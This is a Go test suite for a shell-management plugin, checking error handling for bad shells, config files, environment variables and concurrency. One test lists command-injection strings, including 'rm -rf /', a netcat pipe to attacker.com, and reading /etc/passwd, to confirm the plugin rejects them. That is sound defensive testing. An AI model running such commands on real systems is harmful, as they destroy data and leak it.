package main_test

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest/testhost"
	main "github.com/jameswlane/devex/packages/tool-shell"
)

// Mock logger for Shell error handling tests
type MockShellLogger struct {
	messages []string
	errors   []string
	warnings []string
	silent   bool
}

func (m *MockShellLogger) Printf(format string, args ...any) {
	if !m.silent {
		m.messages = append(m.messages, fmt.Sprintf(format, args...))
	}
}

func (m *MockShellLogger) Println(msg string, args ...any) {
	if !m.silent {
		if len(args) > 0 {
			m.messages = append(m.messages, fmt.Sprintf(msg, args...))
		} else {
			m.messages = append(m.messages, msg)
		}
	}
}

func (m *MockShellLogger) Success(msg string, args ...any) {
	if !m.silent {
		m.messages = append(m.messages, fmt.Sprintf("SUCCESS: "+msg, args...))
	}
}

func (m *MockShellLogger) Warning(msg string, args ...any) {
	if !m.silent {
		m.warnings = append(m.warnings, fmt.Sprintf(msg, args...))
	}
}

func (m *MockShellLogger) ErrorMsg(msg string, args ...any) {
	if !m.silent {
		m.errors = append(m.errors, fmt.Sprintf(msg, args...))
	}
}

func (m *MockShellLogger) Info(msg string, keyvals ...any) {
	if !m.silent {
		m.messages = append(m.messages, "INFO: "+msg)
	}
}

func (m *MockShellLogger) Warn(msg string, keyvals ...any) {
	if !m.silent {
		m.warnings = append(m.warnings, "WARN: "+msg)
	}
}

func (m *MockShellLogger) Error(msg string, err error, keyvals ...any) {
	if !m.silent {
		if err != nil {
			m.errors = append(m.errors, fmt.Sprintf("ERROR: %s - %v", msg, err))
		} else {
			m.errors = append(m.errors, "ERROR: "+msg)
		}
	}
}

func (m *MockShellLogger) Debug(msg string, keyvals ...any) {
	if !m.silent {
		m.messages = append(m.messages, "DEBUG: "+msg)
	}
}

func (m *MockShellLogger) HasError(substring string) bool {
	for _, err := range m.errors {
		if strings.Contains(err, substring) {
			return true
		}
	}
	return false
}

func (m *MockShellLogger) HasWarning(substring string) bool {
	for _, warning := range m.warnings {
		if strings.Contains(warning, substring) {
			return true
		}
	}
	return false
}

func (m *MockShellLogger) Clear() {
	m.messages = nil
	m.errors = nil
	m.warnings = nil
}

func runShellCmd(plugin *main.ShellPlugin, command string, settings map[string]any) error {
	builder := sdktest.NewRequest(command)
	if len(settings) > 0 {
		builder = builder.Settings(settings)
	}
	_, err := sdktest.RunProvider(context.Background(), plugin, builder.Build())
	return err
}

var _ = Describe("Shell Plugin Error Handling", func() {
	var (
		plugin        *main.ShellPlugin
		mockLogger    *MockShellLogger
		originalShell string
		originalPath  string
		tempDir       string
	)

	BeforeEach(func() {
		originalShell = os.Getenv("SHELL")
		originalPath = os.Getenv("PATH")

		var err error
		tempDir, err = os.MkdirTemp("", "shell-test-")
		Expect(err).ToNot(HaveOccurred())

		plugin = main.NewShellPlugin()
		mockLogger = &MockShellLogger{}
		plugin.SetLogger(mockLogger)
	})

	AfterEach(func() {
		if originalShell != "" {
			_ = os.Setenv("SHELL", originalShell)
		} else {
			_ = os.Unsetenv("SHELL")
		}
		_ = os.Setenv("PATH", originalPath)
		_ = os.RemoveAll(tempDir)
		mockLogger.Clear()
	})

	Describe("Shell Detection Failures", func() {
		Context("when SHELL environment variable is not set", func() {
			It("should handle missing SHELL variable gracefully", func() {
				_ = os.Unsetenv("SHELL")

				shell := plugin.DetectCurrentShell()
				Expect(shell).To(Equal("unknown"))
				Expect(shell).To(Not(BeEmpty()))
			})
		})

		Context("when SHELL points to non-existent shell", func() {
			It("should handle invalid shell paths", func() {
				_ = os.Setenv("SHELL", "/nonexistent/shell")

				shell := plugin.DetectCurrentShell()
				Expect(shell).To(Equal("shell"))

				err := runShellCmd(plugin, "setup", nil)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(Not(ContainSubstring("panic")))
			})
		})

		Context("when shell binary is corrupted or missing", func() {
			It("should detect shell unavailability", func() {
				_ = os.Setenv("SHELL", "/usr/bin/nonexistent-shell")
				testhost.SetHome(GinkgoT(), tempDir)

				err := runShellCmd(plugin, "setup", map[string]any{"selected_shell": "bash"})
				if err != nil {
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})
	})

	Describe("Configuration File Errors", func() {
		Context("when shell config files are corrupted", func() {
			It("should handle corrupted shell configuration files", func() {
				configFile := filepath.Join(tempDir, ".bashrc")
				corruptedContent := "\x00\x01\x02invalid_binary_data\xff\xfe"
				Expect(os.WriteFile(configFile, []byte(corruptedContent), 0644)).To(Succeed())

				testhost.SetHome(GinkgoT(), tempDir)
				_ = os.Setenv("SHELL", "/bin/bash")

				err := runShellCmd(plugin, "config", nil)
				if err != nil {
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})

			It("should handle permission denied on config files", func() {
				configFile := filepath.Join(tempDir, ".zshrc")
				Expect(os.WriteFile(configFile, []byte("# test config"), 0000)).To(Succeed())

				testhost.SetHome(GinkgoT(), tempDir)
				_ = os.Setenv("SHELL", "/bin/zsh")

				err := runShellCmd(plugin, "config", nil)
				if err != nil {
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})

		Context("when config directory doesn't exist", func() {
			It("should handle missing home directory", func() {
				testhost.SetHome(GinkgoT(), filepath.Join(tempDir, "missing"))

				err := runShellCmd(plugin, "config", nil)
				if err != nil {
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})
	})

	Describe("Shell Switching Failures", func() {
		Context("when target shell is not available", func() {
			It("should handle unavailable shells gracefully", func() {
				err := runShellCmd(plugin, "switch", map[string]any{"shell": "nonexistent-shell"})
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(SatisfyAny(
					ContainSubstring("shell"),
					ContainSubstring("not available"),
					ContainSubstring("not found"),
				))
				Expect(err.Error()).To(Not(ContainSubstring("panic")))
			})

			It("should handle shells not in PATH", func() {
				err := runShellCmd(plugin, "switch", map[string]any{"shell": "/usr/bin/nonexistent-shell"})
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(Not(ContainSubstring("panic")))
			})
		})

		Context("when chsh command fails", func() {
			It("should handle missing chsh command", func() {
				recorder := sdktest.NewRecorder(GinkgoT(), "which")
				recorder.Script("which", []string{"bash"}, sdktest.Response{Stdout: "/bin/bash\n"})

				err := runShellCmd(plugin, "switch", map[string]any{"shell": "bash"})
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("failed to change shell"))
			})
		})
	})

	Describe("Backup and Restore Failures", func() {
		Context("when backup directory is inaccessible", func() {
			It("should handle backup creation failures", func() {
				readOnlyDir := filepath.Join(tempDir, "readonly")
				Expect(os.Mkdir(readOnlyDir, 0555)).To(Succeed())
				DeferCleanup(func() { _ = os.Chmod(readOnlyDir, 0755) })

				testhost.SetHome(GinkgoT(), readOnlyDir)
				_ = os.Setenv("SHELL", "/bin/bash")

				err := runShellCmd(plugin, "backup", nil)
				if err != nil {
					Expect(err.Error()).To(SatisfyAny(
						ContainSubstring("permission"),
						ContainSubstring("backup"),
						ContainSubstring("failed"),
					))
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})
	})

	Describe("Shell Setup Failures", func() {
		Context("when shell setup encounters errors", func() {
			It("should handle setup failures gracefully", func() {
				err := runShellCmd(plugin, "setup", map[string]any{"selected_shell": "invalid-shell-name"})
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(Not(ContainSubstring("panic")))
				Expect(err.Error()).To(Not(BeEmpty()))
			})

			It("should handle setup with no shell specified", func() {
				testhost.SetHome(GinkgoT(), tempDir)
				err := runShellCmd(plugin, "setup", nil)
				if err != nil {
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})

		Context("when shell profile setup fails", func() {
			It("should handle profile creation failures", func() {
				home := filepath.Join(tempDir, "file")
				Expect(os.WriteFile(home, nil, 0600)).To(Succeed())
				testhost.SetHome(GinkgoT(), home)

				err := runShellCmd(plugin, "setup", map[string]any{"selected_shell": "bash"})
				if err != nil {
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})
	})

	Describe("Invalid Input Handling", func() {
		Context("when provided with dangerous shell names", func() {
			It("should reject dangerous shell command injections", func() {
				dangerousShells := []string{
					"bash; rm -rf /",
					"zsh && malicious-command",
					"fish | nc attacker.com 4444",
					"sh$(rm -rf /)",
					"bash`malicious-command`",
					"/bin/bash; cat /etc/passwd",
				}

				for _, shellName := range dangerousShells {
					err := runShellCmd(plugin, "switch", map[string]any{"shell": shellName})
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(Not(ContainSubstring("command not found")))
				}
			})

			It("should handle invalid shell paths", func() {
				invalidPaths := []string{
					"../../../etc/passwd",
					"/dev/null",
					"",
					" ",
					"\t",
					"\n",
				}

				for _, path := range invalidPaths {
					err := runShellCmd(plugin, "switch", map[string]any{"shell": path})
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})

		Context("when arguments contain special characters", func() {
			It("should handle shell names with special characters safely", func() {
				specialShells := []string{
					"bash'",
					"zsh\"",
					"fish\\",
					"sh&",
					"bash|",
					"zsh>",
					"fish<",
				}

				for _, shell := range specialShells {
					err := runShellCmd(plugin, "setup", map[string]any{"selected_shell": shell})
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})
	})

	Describe("Environment Variable Issues", func() {
		Context("when PATH is corrupted or missing", func() {
			It("should handle missing PATH variable", func() {
				_ = os.Unsetenv("PATH")

				err := runShellCmd(plugin, "switch", map[string]any{"shell": "bash"})
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(Not(ContainSubstring("panic")))
			})

			It("should handle corrupted PATH", func() {
				_ = os.Setenv("PATH", "::::::::nonexistent::::")
				testhost.SetHome(GinkgoT(), tempDir)

				err := runShellCmd(plugin, "setup", map[string]any{"selected_shell": "zsh"})
				if err != nil {
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})

		Context("when HOME is not set or invalid", func() {
			It("should handle missing HOME variable", func() {
				_ = os.Unsetenv("HOME")

				err := runShellCmd(plugin, "config", nil)
				if err != nil {
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})
	})

	Describe("Concurrent Operation Handling", func() {
		Context("when multiple shell operations run simultaneously", func() {
			It("should handle concurrent backup operations", func() {
				testhost.SetHome(GinkgoT(), tempDir)
				_ = os.Setenv("SHELL", "/bin/bash")
				done := make(chan bool, 3)

				for i := 0; i < 3; i++ {
					go func() {
						defer GinkgoRecover()
						_ = runShellCmd(plugin, "backup", nil)
						done <- true
					}()
				}

				for i := 0; i < 3; i++ {
					Eventually(done).Should(Receive())
				}
			})
		})
	})

	Describe("File System Errors", func() {
		Context("when symlinks are broken", func() {
			It("should handle broken symbolic links in config", func() {
				brokenLink := filepath.Join(tempDir, ".broken-bashrc")
				testhost.Symlink(GinkgoT(), "/nonexistent/file", brokenLink)

				testhost.SetHome(GinkgoT(), tempDir)
				_ = os.Setenv("SHELL", "/bin/bash")

				err := runShellCmd(plugin, "config", nil)
				if err != nil {
					Expect(err.Error()).To(Not(ContainSubstring("panic")))
				}
			})
		})
	})

	Describe("Error Message Quality", func() {
		Context("error messages should be actionable", func() {
			It("should provide specific guidance for common shell errors", func() {
				err := runShellCmd(plugin, "switch", map[string]any{"shell": "nonexistent-shell"})
				Expect(err).To(HaveOccurred())
				errorMsg := err.Error()
				Expect(errorMsg).To(Not(ContainSubstring("goroutine")))
				Expect(errorMsg).To(Not(ContainSubstring("runtime error")))
				Expect(errorMsg).To(Not(ContainSubstring("nil pointer")))
				Expect(len(errorMsg)).To(BeNumerically(">", 10))
				Expect(errorMsg).To(Not(Equal("error")))
			})

			It("should include shell context in error messages", func() {
				err := runShellCmd(plugin, "setup", map[string]any{"selected_shell": "invalid-test-shell"})
				Expect(err).To(HaveOccurred())
				errorMsg := err.Error()
				Expect(errorMsg).To(Not(BeEmpty()))
				Expect(errorMsg).To(Not(Equal("failed")))
			})
		})
	})

	Describe("Unknown Command Handling", func() {
		Context("when executing unknown commands", func() {
			It("should return helpful error for unknown commands", func() {
				err := runShellCmd(plugin, "invalid-shell-command", nil)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("unknown command"))
				Expect(err.Error()).To(ContainSubstring("invalid-shell-command"))
			})
		})
	})

	Describe("Shell Detection Edge Cases", func() {
		Context("when dealing with unusual shell configurations", func() {
			It("should handle shells with version suffixes", func() {
				_ = os.Setenv("SHELL", "/usr/bin/bash-5.1")
				Expect(plugin.DetectCurrentShell()).To(Equal("bash-5.1"))
			})

			It("should handle shells in unusual locations", func() {
				_ = os.Setenv("SHELL", "/opt/homebrew/bin/fish")
				testhost.SetHome(GinkgoT(), tempDir)
				Expect(plugin.DetectCurrentShell()).To(Equal("fish"))

				err := runShellCmd(plugin, "setup", nil)
				Expect(err).NotTo(HaveOccurred())
			})
		})
	})
})

var _ = Describe("Shell Plugin Stress Testing", func() {
	var plugin *main.ShellPlugin

	BeforeEach(func() {
		plugin = main.NewShellPlugin()
		mockLogger := &MockShellLogger{silent: true}
		plugin.SetLogger(mockLogger)
	})

	Context("handling rapid shell detection calls", func() {
		It("should handle many shell detection calls efficiently", func() {
			for i := 0; i < 100; i++ {
				shell := plugin.DetectCurrentShell()
				Expect(shell).To(Not(BeEmpty()))
			}
		})
	})

	Context("handling concurrent shell operations", func() {
		It("should not deadlock with concurrent operations", func() {
			done := make(chan bool, 10)
			for i := 0; i < 10; i++ {
				go func() {
					defer GinkgoRecover()
					shell := plugin.DetectCurrentShell()
					Expect(shell).To(Not(BeEmpty()))
					done <- true
				}()
			}
			for i := 0; i < 10; i++ {
				Eventually(done).Should(Receive())
			}
		})
	})
})
